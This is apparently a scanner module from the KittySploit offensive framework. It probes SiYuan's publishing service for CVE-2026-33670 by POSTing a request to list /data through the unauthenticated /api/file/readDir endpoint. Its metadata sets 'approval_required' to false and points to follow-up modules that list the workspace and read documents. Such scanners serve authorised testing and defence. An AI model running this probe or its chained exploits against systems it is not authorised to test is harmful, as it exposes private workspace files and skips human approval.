#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""SiYuan publishing readDir surface (CVE-2026-33670)."""

from __future__ import annotations

import json

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Scanner, Http_client):
    __info__ = {
        "name": "SiYuan CVE-2026-33670 publishing surface",
        "description": (
            "Detects unauthenticated /api/file/readDir on the publishing service. "
            "Workspace listing proof is in the auxiliary module."
        ),
        "author": ["KittySploit Team"],
        "severity": "high",
        "cve": "CVE-2026-33670",
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-33670"],
        "tags": ["web", "scanner", "siyuan", "exposure", "cve-2026-33670"],
        "agent": {
            "risk": "active",
            "effects": ["network_probe"],
            "expected_requests": 2,
            "reversible": True,
            "approval_required": False,
            "produces": ["tech_hints"],
            "chain": {
                "suggested_followups": [
                    "auxiliary/admin/http/siyuan_cve_2026_33670_readdir",
                    "auxiliary/admin/http/siyuan_cve_2026_33669_doc_read",
                ],
            },
        },
    }

    def run(self):
        payload = json.dumps({"path": "/data"})
        r = self.http_request(
            "POST",
            "/api/file/readDir",
            headers={"Content-Type": "application/json"},
            data=payload,
            allow_redirects=False,
        )
        if r and int(r.status_code or 0) == 403:
            self.set_info(
                severity="high",
                cve="CVE-2026-33670",
                reason="SiYuan readDir present but denied (patched?)",
                confidence="low",
            )
            return True
        if r and int(r.status_code or 0) == 200:
            body = r.text or ""
            if '"isDir"' in body:
                self.set_info(
                    severity="high",
                    cve="CVE-2026-33670",
                    reason="SiYuan publishing readDir returned listing JSON",
                    confidence="medium",
                )
                return True
        home = self.http_request("GET", "/", allow_redirects=False)
        if home and "siyuan" in (home.text or "").lower():
            self.set_info(
                severity="medium",
                cve="CVE-2026-33670",
                reason="SiYuan UI (target publishing port 6808 if split)",
                confidence="low",
            )
            return True
        return False